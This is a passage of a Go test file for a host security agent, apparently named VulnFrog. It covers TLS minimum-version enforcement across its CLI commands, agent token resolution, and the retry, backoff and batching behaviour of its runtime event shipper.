	cfg := config.DefaultAgentConfig()
	cfg.NodePosture = true
	cfg.ServerURL = "http://127.0.0.1:1"
	err := resolveAgentTokenForRun(context.Background(), &cfg, stateFile, false)
	if err == nil {
		t.Fatal("node-posture without token or enrollment should fail closed")
	}
	if !strings.Contains(err.Error(), "node-posture") {
		t.Fatalf("error = %v, want node-posture failure", err)
	}

	cfg.AgentToken = "agent-tok"
	if err := resolveAgentTokenForRun(context.Background(), &cfg, stateFile, false); err != nil {
		t.Fatalf("node-posture with explicit token failed: %v", err)
	}

	stateFile2 := filepath.Join(t.TempDir(), "agent2.token")
	if err := saveAgentToken(stateFile2, "stored-token"); err != nil {
		t.Fatalf("saveAgentToken: %v", err)
	}
	cfg2 := config.DefaultAgentConfig()
	cfg2.NodePosture = true
	if err := resolveAgentTokenForRun(context.Background(), &cfg2, stateFile2, false); err != nil || cfg2.AgentToken != "stored-token" {
		t.Fatalf("node-posture state token resolve = (%q, %v)", cfg2.AgentToken, err)
	}
}

func newTLSVersionTestServer(t *testing.T, version uint16, handler http.Handler) (*httptest.Server, *int32, *atomic.Int32) {
	t.Helper()
	var hits int32
	var handshakes atomic.Int32
	srv := httptest.NewUnstartedServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		atomic.AddInt32(&hits, 1)
		handler.ServeHTTP(w, r)
	}))
	srv.TLS = &tls.Config{
		MinVersion: version,
		MaxVersion: version,
		GetConfigForClient: func(*tls.ClientHelloInfo) (*tls.Config, error) {
			handshakes.Add(1)
			return nil, nil
		},
	}
	srv.StartTLS()
	t.Cleanup(srv.Close)
	return srv, &hits, &handshakes
}

func TestNewClientTLSMinVersionDefaultsAndEnforcement(t *testing.T) {
	t.Parallel()
	defaultClient := NewClient("https://example.test", "token", false)
	defaultTLS := defaultClient.HTTP.Transport.(*http.Transport).TLSClientConfig
	if defaultTLS.InsecureSkipVerify {
		t.Fatal("NewClient default InsecureSkipVerify = true, want false")
	}
	if defaultTLS.MinVersion != tls.VersionTLS12 {
		t.Fatalf("NewClient default MinVersion = %#x, want TLS 1.2", defaultTLS.MinVersion)
	}
	client13 := NewClient("https://example.test", "token", false, tls.VersionTLS13)
	if got := client13.HTTP.Transport.(*http.Transport).TLSClientConfig.MinVersion; got != tls.VersionTLS13 {
		t.Fatalf("NewClient TLS 1.3 MinVersion = %#x, want TLS 1.3", got)
	}

	handler := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"ok":true}`))
	})
	srv12, hits12, _ := newTLSVersionTestServer(t, tls.VersionTLS12, handler)
	defaultInsecure := NewClient(srv12.URL, "token", true)
	if _, err := defaultInsecure.Heartbeat(context.Background(), HeartbeatRequest{}); err != nil {
		t.Fatalf("default client failed against TLS 1.2 server: %v", err)
	}
	if got := atomic.LoadInt32(hits12); got != 1 {
		t.Fatalf("default client hits = %d, want 1", got)
	}
	client13Insecure := NewClient(srv12.URL, "token", true, tls.VersionTLS13)
	if _, err := client13Insecure.Heartbeat(context.Background(), HeartbeatRequest{}); err == nil {
		t.Fatal("TLS 1.3 client connected to a TLS 1.2-only server")
	}
	if got := atomic.LoadInt32(hits12); got != 1 {
		t.Fatalf("TLS 1.3 client reached TLS 1.2 server, hits = %d", got)
	}

	srv13, hits13, _ := newTLSVersionTestServer(t, tls.VersionTLS13, handler)
	client13OK := NewClient(srv13.URL, "token", true, tls.VersionTLS13)
	if _, err := client13OK.Heartbeat(context.Background(), HeartbeatRequest{}); err != nil {
		t.Fatalf("TLS 1.3 client failed against TLS 1.3 server: %v", err)
	}
	if got := atomic.LoadInt32(hits13); got != 1 {
		t.Fatalf("TLS 1.3 client hits = %d, want 1", got)
	}
}

func TestAgentCLITLSMinVersionPrecedence(t *testing.T) {
	origSleep := retrySleepFn
	t.Cleanup(func() { retrySleepFn = origSleep })
	var sleeps []time.Duration
	retrySleepFn = func(ctx context.Context, d time.Duration) error {
		if err := ctx.Err(); err != nil {
			return err
		}
		sleeps = append(sleeps, d)
		return nil
	}

	type scenario struct {
		name    string
		flag    string
		env     string
		yaml    string
		allowed bool
	}
	scenarios := []scenario{
		{name: "default 1.2", allowed: true},
		{name: "yaml 1.3", yaml: "1.3", allowed: false},
		{name: "env 1.3 over yaml 1.2", env: "1.3", yaml: "1.2", allowed: false},
		{name: "flag 1.2 over env 1.3 and yaml 1.3", flag: "1.2", env: "1.3", yaml: "1.3", allowed: true},
		{name: "flag 1.3 over env 1.2 and yaml 1.2", flag: "1.3", env: "1.2", yaml: "1.2", allowed: false},
	}
	commands := []string{"pair", "enroll", "scan", "run"}

	for _, tc := range scenarios {
		t.Run(tc.name, func(t *testing.T) {
			unsetEnvForTest(t, "VULNFROG_AGENT_TLS_MIN_VERSION")
			if tc.env != "" {
				t.Setenv("VULNFROG_AGENT_TLS_MIN_VERSION", tc.env)
			}
			t.Setenv("VULNFROG_INSECURE_SKIP_TLS", "true")
			t.Setenv("VULNFROG_SERVER_URL", "")
			t.Setenv("VULNFROG_AGENT_TOKEN", "")
			t.Setenv("VULNFROG_ENROLL_TOKEN", "")
			t.Setenv("VULNFROG_ENROLLMENT_TOKEN", "")
			t.Setenv("VULNFROG_NODE_POSTURE", "")
			cfgPath := ""
			if tc.yaml != "" {
				cfgPath = filepath.Join(t.TempDir(), "agent.yaml")
				if err := os.WriteFile(cfgPath, []byte("tls_min_version: \""+tc.yaml+"\"\n"), 0o600); err != nil {
					t.Fatalf("write config: %v", err)
				}
			}
			for _, cmd := range commands {
				t.Run(cmd, func(t *testing.T) {
					sleeps = nil
					srv, hits, handshakes := newTLSVersionTestServer(t, tls.VersionTLS12, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
						w.Header().Set("Content-Type", "application/json")
						switch cmd {
						case "pair":
							_ = json.NewEncoder(w).Encode(PairStartResponse{
								PairingID:   "pair-1",
								PairingCode: "PAIR-1234",
								PollSecret:  "poll-secret",
								ExpiresAt:   time.Now().Add(time.Minute),
							})
						case "enroll":
							_ = json.NewEncoder(w).Encode(EnrollResponse{HostID: "host-1", AgentToken: "agent-token-1", WorkspaceID: "ws-1"})
						case "scan":
							_ = json.NewEncoder(w).Encode(SnapshotResponse{SnapshotID: "snap-1", HostID: "host-1"})
						case "run":
							w.WriteHeader(http.StatusBadRequest)
							_, _ = w.Write([]byte("enroll rejected"))
						}
					}))
					stateFile := filepath.Join(t.TempDir(), "agent.token")
					args := []string{cmd}
					switch cmd {
					case "pair":
						args = append(args, "--non-blocking", "--insecure-skip-tls", "--state-file", stateFile)
					case "enroll":
						args = append(args, "--insecure-skip-tls", "--enroll", "enroll-token", "--state-file", stateFile)
					case "scan":
						args = append(args, "--submit", "--token", "agent-token", "--state-file", stateFile, "--node-posture", "--node-name", "node-1", "--host-root", t.TempDir())
					case "run":
						args = append(args, "--enroll", "enroll-token", "--state-file", stateFile)
					}
					args = append(args, "--server", srv.URL)
					if cfgPath != "" {
						args = append(args, "--config", cfgPath)
					}
					if tc.flag != "" {
						args = append(args, "--tls-min-version", tc.flag)
					}
					code, _, stderr := captureCLIOutput(t, func() int {
						return runCLI(args)
					})
					gotHits := atomic.LoadInt32(hits)
					gotHandshakes := handshakes.Load()
					if tc.allowed {
						if gotHits != 1 {
							t.Fatalf("%s did not reach server with min TLS 1.2: hits=%d code=%d stderr=%s", cmd, gotHits, code, stderr)
						}
						if gotHandshakes != 1 {
							t.Fatalf("%s TLS handshakes = %d, want 1", cmd, gotHandshakes)
						}
						if len(sleeps) != 0 {
							t.Fatalf("%s retry sleeps = %v, want none", cmd, sleeps)
						}
						if cmd == "run" {
							if code == 0 || !strings.Contains(stderr, "enroll rejected") {
								t.Fatalf("run expected enroll rejection, code=%d stderr=%s", code, stderr)
							}
						} else if code != 0 {
							t.Fatalf("%s exit = %d, stderr = %s", cmd, code, stderr)
						}
					} else {
						if gotHits != 0 {
							t.Fatalf("%s reached TLS 1.2 server despite TLS 1.3 minimum: hits=%d stderr=%s", cmd, gotHits, stderr)
						}
						wantHandshakes, wantSleeps := int32(1), 0
						if cmd == "run" {
							wantHandshakes, wantSleeps = 3, 2
						}
						if gotHandshakes != wantHandshakes {
							t.Fatalf("%s TLS handshakes = %d, want %d", cmd, gotHandshakes, wantHandshakes)
						}
						if len(sleeps) != wantSleeps {
							t.Fatalf("%s retry sleeps = %v, want %d", cmd, sleeps, wantSleeps)
						}
						if wantSleeps == 2 {
							if sleeps[0] < 500*time.Millisecond || sleeps[0] >= 1500*time.Millisecond {
								t.Fatalf("%s first retry sleep = %s, want within [500ms, 1.5s)", cmd, sleeps[0])
							}
							if sleeps[1] < time.Second || sleeps[1] >= 3*time.Second {
								t.Fatalf("%s second retry sleep = %s, want within [1s, 3s)", cmd, sleeps[1])
							}
						}
						if code == 0 {
							t.Fatalf("%s unexpectedly succeeded against TLS 1.2 server with TLS 1.3 minimum", cmd)
						}
						if !strings.Contains(stderr, "tls:") && !strings.Contains(stderr, "protocol version") && !strings.Contains(stderr, "remote error") {
							t.Fatalf("%s expected TLS negotiation failure, got code=%d stderr=%q", cmd, code, stderr)
						}
					}
				})
			}
		})
	}
}

func TestAgentCLIRejectsEmptyTLSMinVersionEnv(t *testing.T) {
	for _, cmd := range []string{"pair", "enroll", "scan", "run"} {
		t.Run(cmd, func(t *testing.T) {
			t.Setenv("VULNFROG_AGENT_TLS_MIN_VERSION", "")
			code, _, stderr := captureCLIOutput(t, func() int {
				return runCLI([]string{cmd})
			})
			if code != 1 {
				t.Fatalf("%s with empty VULNFROG_AGENT_TLS_MIN_VERSION exit = %d, want 1 (stderr: %s)", cmd, code, stderr)
			}
			if !strings.Contains(stderr, "VULNFROG_AGENT_TLS_MIN_VERSION") {
				t.Fatalf("stderr = %q, want VULNFROG_AGENT_TLS_MIN_VERSION error", stderr)
			}
		})
	}
}

func TestAgentCLIRejectsInvalidTLSMinVersionFlag(t *testing.T) {
	for _, cmd := range []string{"pair", "enroll", "scan", "run"} {
		for _, value := range []string{"", "1.1", "bogus"} {
			t.Run(cmd+"/"+value, func(t *testing.T) {
				unsetEnvForTest(t, "VULNFROG_AGENT_TLS_MIN_VERSION")
				t.Setenv("VULNFROG_ENROLL_TOKEN", "enroll-token")
				t.Setenv("VULNFROG_INSECURE_SKIP_TLS", "")
				code, _, stderr := captureCLIOutput(t, func() int {
					return runCLI([]string{cmd, "--tls-min-version", value})
				})
				if code != 2 {
					t.Fatalf("%s --tls-min-version %q exit = %d, want 2 (stderr: %s)", cmd, value, code, stderr)
				}
				if !strings.Contains(stderr, "invalid TLS min version") {
					t.Fatalf("stderr = %q, want invalid TLS min version", stderr)
				}
			})
		}
	}
}

func decodeRuntimeBatchForTest(t *testing.T, r *http.Request) (RuntimeRequest, bool) {
	t.Helper()
	zr, err := gzip.NewReader(r.Body)
	if err != nil {
		t.Errorf("gzip.NewReader: %v", err)
		return RuntimeRequest{}, false
	}
	defer zr.Close()
	raw, err := io.ReadAll(zr)
	if err != nil {
		t.Errorf("read runtime body: %v", err)
		return RuntimeRequest{}, false
	}
	var req RuntimeRequest
	if err := json.Unmarshal(raw, &req); err != nil {
		t.Errorf("decode runtime body: %v", err)
		return RuntimeRequest{}, false
	}
	return req, true
}

func runtimeEventIDsForTest(events []models.RuntimeEvent) []string {
	ids := make([]string, len(events))
	for i := range events {
		ids[i] = events[i].ID
	}
	return ids
}

func TestRuntimeEventIDsPreservedAcrossRequeueAndRetry(t *testing.T) {
	origSleep, origMaxAttempts := retrySleepFn, runtimeDispatchMaxAttempts
	retrySleepFn = func(ctx context.Context, _ time.Duration) error { return ctx.Err() }
	runtimeDispatchMaxAttempts = 2
	t.Cleanup(func() {
		retrySleepFn = origSleep
		runtimeDispatchMaxAttempts = origMaxAttempts
	})

	var fail atomic.Bool
	fail.Store(true)
	var requests atomic.Int32
	var mu sync.Mutex
	var sentIDs []string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		requests.Add(1)
		req, ok := decodeRuntimeBatchForTest(t, r)
		if !ok {
			w.WriteHeader(http.StatusBadRequest)
			return
		}
		if fail.Load() {
			w.WriteHeader(http.StatusInternalServerError)
			_, _ = w.Write([]byte(`{"error":"boom"}`))
			return
		}
		mu.Lock()
		sentIDs = append(sentIDs, runtimeEventIDsForTest(req.Events)...)
		mu.Unlock()
		w.Header().Set("Content-Type", "application/json")
		_ = json.NewEncoder(w).Encode(RuntimeResponse{Accepted: len(req.Events)})
	}))
	defer srv.Close()
	client := NewClient(srv.URL, "secret-token", false)
	sensor := ebpf.NewSensor(ebpf.SensorOptions{MaxBuffer: 10})
	sensor.Enqueue(models.RuntimeEvent{PID: 1, Comm: "crit", Severity: models.SeverityCritical})
	sensor.Enqueue(models.RuntimeEvent{PID: 2, Comm: "norm"})
	select {
	case <-sensor.UrgentNotify():
	default:
		t.Fatal("expected initial critical urgency signal")
	}
	drained := sensor.DrainEvents()
	if len(drained) != 2 {
		t.Fatalf("drained %d events, want 2", len(drained))
	}
	ids := runtimeEventIDsForTest(drained)
	if !strings.HasPrefix(ids[0], "rte_") || !strings.HasPrefix(ids[1], "rte_") || ids[0] == ids[1] {
		t.Fatalf("event IDs = %v, want unique rte_ IDs", ids)
	}
	sensor.RequeueFailed(drained)
	if sensor.HasPendingUrgent() {
		t.Fatal("RequeueFailed must not mark pending urgency")
	}
	select {
	case <-sensor.UrgentNotify():
		t.Fatal("RequeueFailed unexpectedly signaled UrgentNotify")
	default:
	}

	if err := shipRuntimeEvents(context.Background(), sensor, client); err == nil {
		t.Fatal("shipRuntimeEvents() error = nil, want failure")
	}
	if sensor.HasPendingUrgent() {
		t.Fatal("failed ship requeue must not mark pending urgency")
	}
	select {
	case <-sensor.UrgentNotify():
		t.Fatal("failed ship requeue unexpectedly signaled UrgentNotify")
	default:
	}
	requeued := sensor.DrainEvents()
	if got := runtimeEventIDsForTest(requeued); !reflect.DeepEqual(got, ids) {
		t.Fatalf("requeued IDs = %v, want %v", got, ids)
	}
	sensor.RequeueFailed(requeued)
	fail.Store(false)
	if err := shipRuntimeEvents(context.Background(), sensor, client); err != nil {
		t.Fatalf("retry shipRuntimeEvents() error = %v", err)
	}
	mu.Lock()
	got := append([]string(nil), sentIDs...)
	mu.Unlock()
	if !reflect.DeepEqual(got, ids) {
		t.Fatalf("delivered IDs = %v, want preserved %v", got, ids)
	}
}

func TestRuntimeShipperAdaptive413AndAttemptBudget(t *testing.T) {
	origBytes, origEvents, origSleep, origAttempts := maxTelemetryBatchBytes, maxTelemetryBatchEvents, retrySleepFn, runtimeDispatchMaxAttempts
	retrySleepFn = func(ctx context.Context, _ time.Duration) error { return ctx.Err() }
	t.Cleanup(func() {
		maxTelemetryBatchBytes = origBytes
		maxTelemetryBatchEvents = origEvents
		retrySleepFn = origSleep
		runtimeDispatchMaxAttempts = origAttempts
	})

	t.Run("adaptive 413 learns ceiling and eventually delivers all in order", func(t *testing.T) {
		var mu sync.Mutex
		var delivered []string
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			req, ok := decodeRuntimeBatchForTest(t, r)
			if !ok {
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			if len(req.Events) > 2 {
				w.WriteHeader(http.StatusRequestEntityTooLarge)
				_, _ = w.Write([]byte(`{"error":"too large"}`))
				return
			}
			mu.Lock()
			delivered = append(delivered, runtimeEventIDsForTest(req.Events)...)
			mu.Unlock()
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(RuntimeResponse{Accepted: len(req.Events)})
		}))
		defer srv.Close()
		client := NewClient(srv.URL, "secret-token", false)
		sensor := ebpf.NewSensor(ebpf.SensorOptions{MaxBuffer: 20})
		want := make([]string, 0, 9)
		for i := 0; i < 9; i++ {
			eventID := "rte_seq_" + strconv.Itoa(i)
			want = append(want, eventID)
			sensor.Enqueue(models.RuntimeEvent{ID: eventID, PID: uint32(i + 1), Comm: "proc"})
		}
		state := newRuntimeShipperState()
		firstErr := shipRuntimeEventsWithState(context.Background(), sensor, client, state)
		if firstErr != nil && !errors.Is(firstErr, errRuntimeDispatchBudgetExhausted) {
			t.Fatalf("first ship error = %v", firstErr)
		}
		if state.maxBatchEvents != 2 {
			t.Fatalf("learned maxBatchEvents = %d, want 2", state.maxBatchEvents)
		}
		if err := shipRuntimeEventsWithState(context.Background(), sensor, client, state); err != nil {
			t.Fatalf("second ship error = %v", err)
		}
		if state.maxBatchEvents != 4 {
			t.Fatalf("clean dispatch recovered maxBatchEvents = %d, want 4", state.maxBatchEvents)
		}
		if remaining := sensor.DrainEvents(); len(remaining) != 0 {
			t.Fatalf("remaining buffered events = %d, want 0", len(remaining))
		}
		if st := sensor.Status(); st.DeliveryDropped != 0 {
			t.Fatalf("DeliveryDropped = %d, want 0", st.DeliveryDropped)
		}
		mu.Lock()
		got := append([]string(nil), delivered...)
		mu.Unlock()
		if !reflect.DeepEqual(got, want) {
			t.Fatalf("delivered IDs = %v, want %v", got, want)
		}
		state.onCleanSuccess()
		if state.maxBatchEvents != 8 {
			t.Fatalf("recovered maxBatchEvents = %d, want 8", state.maxBatchEvents)
		}
		state.onSplit413(3)
		if state.maxBatchEvents != 1 {
			t.Fatalf("split ceiling = %d, want 1", state.maxBatchEvents)
		}
		state.onCleanSuccess()
		state.onCleanSuccess()
		if state.maxBatchEvents > max(1, maxTelemetryBatchEvents) {
			t.Fatalf("maxBatchEvents = %d, want capped at %d", state.maxBatchEvents, maxTelemetryBatchEvents)
		}
	})

	t.Run("dropped dispatch does not increase batch ceiling", func(t *testing.T) {
		maxTelemetryBatchEvents = 500
		var requests atomic.Int32
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			requests.Add(1)
			if _, ok := decodeRuntimeBatchForTest(t, r); !ok {
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			w.WriteHeader(http.StatusBadRequest)
			_, _ = w.Write([]byte(`{"error":"bad event"}`))
		}))
		defer srv.Close()
		client := NewClient(srv.URL, "secret-token", false)
		state := newRuntimeShipperState()
		state.maxBatchEvents = 2
		sensor := ebpf.NewSensor(ebpf.SensorOptions{MaxBuffer: 10})
		sensor.Enqueue(models.RuntimeEvent{ID: "rte_bad_400", PID: 1, Comm: "bad"})
		if err := shipRuntimeEventsWithState(context.Background(), sensor, client, state); err != nil {
			t.Fatalf("400 drop ship error = %v", err)
		}
		if state.maxBatchEvents != 2 {
			t.Fatalf("maxBatchEvents after 400 drop = %d, want 2", state.maxBatchEvents)
		}
		if st := sensor.Status(); st.DeliveryDropped != 1 {
			t.Fatalf("DeliveryDropped after 400 drop = %d, want 1", st.DeliveryDropped)
		}
		sensor.Enqueue(models.RuntimeEvent{ID: strings.Repeat("x", maxTelemetryBatchBytes), PID: 2, Comm: "huge"})
		if err := shipRuntimeEventsWithState(context.Background(), sensor, client, state); err != nil {
			t.Fatalf("oversized drop ship error = %v", err)
		}
		if state.maxBatchEvents != 2 {
			t.Fatalf("maxBatchEvents after oversized drop = %d, want 2", state.maxBatchEvents)
		}
		if got := requests.Load(); got != 1 {
			t.Fatalf("HTTP requests = %d, want 1", got)
		}
	})

	t.Run("aggregate attempt budget requeues unsent FIFO once", func(t *testing.T) {
		runtimeDispatchMaxAttempts = 2
		maxTelemetryBatchEvents = 2
		var requests atomic.Int32
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			requests.Add(1)
			if _, ok := decodeRuntimeBatchForTest(t, r); !ok {
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			w.WriteHeader(http.StatusInternalServerError)
			_, _ = w.Write([]byte(`{"error":"boom"}`))
		}))
		defer srv.Close()
		client := NewClient(srv.URL, "secret-token", false)
		sensor := ebpf.NewSensor(ebpf.SensorOptions{MaxBuffer: 20})
		want := []string{"rte_b1", "rte_b2", "rte_b3", "rte_b4"}
		for i, eventID := range want {
			sensor.Enqueue(models.RuntimeEvent{ID: eventID, PID: uint32(i + 1), Comm: "proc"})
		}
		err := shipRuntimeEvents(context.Background(), sensor, client)
		if err == nil {
			t.Fatal("shipRuntimeEvents() error = nil, want failure")
		}
		if got := requests.Load(); got != 2 {
			t.Fatalf("HTTP attempts = %d, want 2", got)
		}
		requeued := sensor.DrainEvents()
		if got := runtimeEventIDsForTest(requeued); !reflect.DeepEqual(got, want) {
			t.Fatalf("requeued IDs = %v, want %v", got, want)
		}
		if st := sensor.Status(); st.DeliveryDropped != 0 {
			t.Fatalf("DeliveryDropped = %d, want 0", st.DeliveryDropped)
		}
	})
}

func TestRuntimeShipperCancellationRequeuesFIFO(t *testing.T) {
	origSleep, origAttempts := retrySleepFn, runtimeDispatchMaxAttempts
	retrySleepFn = func(ctx context.Context, _ time.Duration) error { return ctx.Err() }
	runtimeDispatchMaxAttempts = 3
	t.Cleanup(func() {
		retrySleepFn = origSleep
		runtimeDispatchMaxAttempts = origAttempts
	})

	t.Run("canceled context before ship", func(t *testing.T) {
		var requests atomic.Int32
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			requests.Add(1)
			w.WriteHeader(http.StatusOK)
		}))
		defer srv.Close()
		client := NewClient(srv.URL, "secret-token", false)
		sensor := ebpf.NewSensor(ebpf.SensorOptions{MaxBuffer: 10})
		sensor.Enqueue(models.RuntimeEvent{ID: "rte_c1", PID: 1, Comm: "a"})
		sensor.Enqueue(models.RuntimeEvent{ID: "rte_c2", PID: 2, Comm: "b", Severity: models.SeverityCritical})
		ctx, cancel := context.WithCancel(context.Background())
		cancel()
		err := shipRuntimeEvents(ctx, sensor, client)
		if !errors.Is(err, context.Canceled) {
			t.Fatalf("ship error = %v, want context.Canceled", err)
		}
		if got := requests.Load(); got != 0 {
			t.Fatalf("requests = %d, want 0", got)
		}
		requeued := sensor.DrainEvents()
		if got := runtimeEventIDsForTest(requeued); !reflect.DeepEqual(got, []string{"rte_c2", "rte_c1"}) {
			t.Fatalf("requeued IDs = %v, want [rte_c2 rte_c1]", got)
		}
	})

	t.Run("canceled during in-flight HTTP", func(t *testing.T) {
		started := make(chan struct{}, 1)
		release := make(chan struct{})
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			started <- struct{}{}
			<-release
			w.WriteHeader(http.StatusOK)
		}))
		defer srv.Close()
		defer close(release)
		client := NewClient(srv.URL, "secret-token", false)
		sensor := ebpf.NewSensor(ebpf.SensorOptions{MaxBuffer: 10})
		sensor.Enqueue(models.RuntimeEvent{ID: "rte_mid", PID: 1, Comm: "a"})
		ctx, cancel := context.WithCancel(context.Background())
		defer cancel()
		done := make(chan error, 1)
		go func() { done <- shipRuntimeEvents(ctx, sensor, client) }()
		select {
		case <-started:
		case <-time.After(time.Second):
			t.Fatal("timed out waiting for in-flight request")
		}
		cancel()
		select {
		case err := <-done:
			if err == nil {
				t.Fatal("ship error = nil, want cancellation error")
			}
		case <-time.After(time.Second):
			t.Fatal("timed out waiting for canceled ship")
		}
		requeued := sensor.DrainEvents()
		if len(requeued) != 1 || requeued[0].ID != "rte_mid" {
			t.Fatalf("requeued = %+v, want rte_mid preserved", requeued)
		}
	})
}

func TestRuntimeShipperPreservesRetryAfterAcrossDispatchTimeout(t *testing.T) {
	origTimeout, origSleep := runtimeDispatchTimeout, retrySleepFn
	t.Cleanup(func() {
		runtimeDispatchTimeout = origTimeout
		retrySleepFn = origSleep
	})

	t.Run("deadline shorter than Retry-After returns status error promptly", func(t *testing.T) {
		runtimeDispatchTimeout = 100 * time.Millisecond
		retrySleepFn = origSleep
		var requests atomic.Int32
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			requests.Add(1)
			if _, ok := decodeRuntimeBatchForTest(t, r); !ok {
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			w.Header().Set("Retry-After", "60")
			w.WriteHeader(http.StatusTooManyRequests)
			_, _ = w.Write([]byte(`{"error":"rate limited"}`))
		}))
		defer srv.Close()
		client := NewClient(srv.URL, "secret-token", false)
		sensor := ebpf.NewSensor(ebpf.SensorOptions{MaxBuffer: 10})
		sensor.Enqueue(models.RuntimeEvent{ID: "rte_retry_after", PID: 1, Comm: "a"})
		before := agentNowFn()
		start := time.Now()
		err := shipRuntimeEventsWithState(context.Background(), sensor, client, newRuntimeShipperState())
		elapsed := time.Since(start)
		var statusErr *apiStatusError
		if !errors.As(err, &statusErr) || statusErr.StatusCode != http.StatusTooManyRequests {
			t.Fatalf("ship error = %v, want 429 status error", err)
		}
		if statusErr.RetryAfter != 60*time.Second {
			t.Fatalf("RetryAfter = %s, want 60s", statusErr.RetryAfter)
		}
		if elapsed >= runtimeDispatchTimeout {
			t.Fatalf("dispatch took %s, want prompt return before %s", elapsed, runtimeDispatchTimeout)
		}
		if got := requests.Load(); got != 1 {
			t.Fatalf("requests = %d, want 1", got)
		}
		var backoff runtimeBackoff
		recordNow := agentNowFn()
		backoff.record(recordNow, err, 0)
		if backoff.until.Before(recordNow.Add(60 * time.Second)) {
			t.Fatalf("backoff until = %s, want >= %s", backoff.until, recordNow.Add(60*time.Second))
		}
		if backoff.until.Before(before.Add(60 * time.Second)) {
			t.Fatalf("backoff until = %s, want >= %s", backoff.until, before.Add(60*time.Second))
		}
		if !backoff.active(recordNow.Add(59*time.Second)) || backoff.active(recordNow.Add(60*time.Second)) {
			t.Fatalf("backoff active window wrong: until=%s", backoff.until)
		}
		requeued := sensor.DrainEvents()
		if len(requeued) != 1 || requeued[0].ID != "rte_retry_after" {
			t.Fatalf("requeued = %+v, want rte_retry_after", requeued)
		}
	})

	t.Run("interrupted retry sleep preserves status error", func(t *testing.T) {
		runtimeDispatchTimeout = 2 * time.Second
		retrySleepFn = func(ctx context.Context, _ time.Duration) error {
			return context.DeadlineExceeded
		}
		var requests atomic.Int32
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			requests.Add(1)
			if _, ok := decodeRuntimeBatchForTest(t, r); !ok {
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			w.Header().Set("Retry-After", "1")
			w.WriteHeader(http.StatusTooManyRequests)
			_, _ = w.Write([]byte(`{"error":"rate limited"}`))
		}))
		defer srv.Close()
		client := NewClient(srv.URL, "secret-token", false)
		sensor := ebpf.NewSensor(ebpf.SensorOptions{MaxBuffer: 10})
		sensor.Enqueue(models.RuntimeEvent{ID: "rte_retry_sleep", PID: 1, Comm: "a"})
		err := shipRuntimeEventsWithState(context.Background(), sensor, client, newRuntimeShipperState())
		var statusErr *apiStatusError
		if !errors.As(err, &statusErr) || statusErr.StatusCode != http.StatusTooManyRequests {
			t.Fatalf("ship error = %v, want 429 status error", err)
		}
		if statusErr.RetryAfter != time.Second {
			t.Fatalf("RetryAfter = %s, want 1s", statusErr.RetryAfter)
		}
		if got := requests.Load(); got != 1 {
			t.Fatalf("requests = %d, want 1", got)
		}
	})
}

func TestRuntimeBackoff(t *testing.T) {
	t.Parallel()
	now := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	var b runtimeBackoff
	if b.active(now) {
		t.Fatal("zero backoff must be inactive")
	}
	var err = &apiStatusError{StatusCode: http.StatusServiceUnavailable}
	b.record(now, err, 0)
	if !b.active(now.Add(499*time.Millisecond)) || b.active(now.Add(500*time.Millisecond)) {
		t.Fatalf("backoff active window wrong: until=%s", b.until)
	}
	if b.failures != 1 {
		t.Fatalf("failures = %d, want 1", b.failures)
	}
	b.record(now, err, 0)
	if !b.active(now.Add(time.Second-time.Millisecond)) || b.active(now.Add(time.Second)) {
		t.Fatalf("second backoff active window wrong: until=%s", b.until)
	}
	retryAfter := &apiStatusError{StatusCode: http.StatusTooManyRequests, RetryAfter: 4 * time.Second}
	b.record(now, retryAfter, 0)
	if !b.active(now.Add(4*time.Second-time.Millisecond)) || b.active(now.Add(4*time.Second)) {
		t.Fatalf("Retry-After backoff wrong: until=%s", b.until)
	}
	b.record(now, nil, 0)
	if b.failures != 0 || !b.until.IsZero() || b.active(now) {
		t.Fatalf("success did not reset backoff: %+v", b)
	}
	for i := 0; i < 10; i++ {
		b.record(now, err, 0)
	}
	if b.failures != 6 {
		t.Fatalf("failures = %d, want capped at 6", b.failures)
	}
}

func TestRunRuntimeShipperHighWater(t *testing.T) {
	origAttempts, origJitter := runtimeDispatchMaxAttempts, retryJitterUnitFn
	runtimeDispatchMaxAttempts = 1
	retryJitterUnitFn = func() float64 { return 0 }
	t.Cleanup(func() {
		runtimeDispatchMaxAttempts, retryJitterUnitFn = origAttempts, origJitter
	})
	synctest.Test(t, func(t *testing.T) {
		batches := make(chan []string, 4)
		var attempts int
		client := inMemoryAgentClient(func(w http.ResponseWriter, r *http.Request) {
			req, ok := decodeRuntimeBatchForTest(t, r)
			if !ok {
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			batches <- runtimeEventIDsForTest(req.Events)
			attempts++
			if attempts == 2 {
				w.Header().Set("Retry-After", "7")
				w.WriteHeader(http.StatusTooManyRequests)
				return
			}
			_ = json.NewEncoder(w).Encode(RuntimeResponse{Accepted: len(req.Events)})
		})
		ctx, cancel := context.WithCancel(context.Background())
		defer cancel()
		sensor := ebpf.NewSensor(ebpf.SensorOptions{MaxBuffer: 4})
		go runRuntimeShipper(ctx, sensor, client, time.Hour, 0, false)
		enqueue := func(ids ...string) {
			for _, id := range ids {
				sensor.Enqueue(models.RuntimeEvent{ID: id, Severity: models.SeverityInfo})
			}
		}
		checkBatch := func(want ...string) {
			t.Helper()
			synctest.Wait()
			select {
			case got := <-batches:
				if !slices.Equal(got, want) {
					t.Fatalf("shipped %v, want %v", got, want)
				}
			default:
				if len(want) > 0 {
